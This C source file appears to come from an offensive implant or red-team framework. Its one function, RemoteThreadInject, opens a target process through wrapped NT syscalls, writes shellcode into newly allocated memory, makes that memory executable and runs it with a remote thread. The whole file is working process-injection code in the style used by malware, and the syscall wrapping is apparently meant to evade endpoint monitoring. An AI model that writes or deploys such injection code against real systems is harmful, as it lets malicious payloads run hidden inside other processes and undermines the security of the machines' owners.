#include "Inject.h"
#include "Common.h"
#include "Globals.h"
#include "Syscalls.h"

/**
 * @brief 通过 NT 进程/内存/线程原语向目标进程写入负载并创建远程线程
 *
 * @param[in]  pid  目标进程 PID
 * @param[in]  sc   负载描述结构指针
 *
 * @return bool  成功创建远程线程返回 true，否则返回 false
 */
bool RemoteThreadInject(DWORD pid, ShellCode* sc) {
    if (!pid || !sc || !sc->code || !sc->len) {
        return false;
    }

    bool              ok = false;
    HANDLE            hProcess = NULL;
    HANDLE            hThread = NULL;
    CLIENT_ID         ClientId = { 0 };
    OBJECT_ATTRIBUTES ObjectAttributes = { 0 };

    ClientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    ObjectAttributes.Length = sizeof(OBJECT_ATTRIBUTES);

    if (NT_SUCCESS(CHARON_NT(NtOpenProcess)(&hProcess, PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, &ObjectAttributes, &ClientId))) {
        PVOID  RegionAddress = NULL;
        SIZE_T RegionSize = sc->len;
        if (NT_SUCCESS(CHARON_NT(NtAllocateVirtualMemory)(hProcess, &RegionAddress, 0, &RegionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE))) {
            if (NT_SUCCESS(CHARON_NT(NtWriteVirtualMemory)(hProcess, RegionAddress, sc->code, sc->len, NULL))) {
                ULONG OldProtect = 0;
                if (NT_SUCCESS(CHARON_NT(NtProtectVirtualMemory)(hProcess, &RegionAddress, &RegionSize, PAGE_EXECUTE_READ, &OldProtect))) {
                    if (NT_SUCCESS(CHARON_NT(NtCreateThreadEx)(&hThread, THREAD_ALL_ACCESS, NULL, hProcess, RegionAddress, NULL, 0, 0, 0, 0, NULL))) {
                        ok = true;
                    }
                }
            }
        }
    }

    if (hThread) {
        CHARON_NT(NtClose)(hThread);
    }
    if (hProcess) {
        CHARON_NT(NtClose)(hProcess);
    }

    return ok;
}
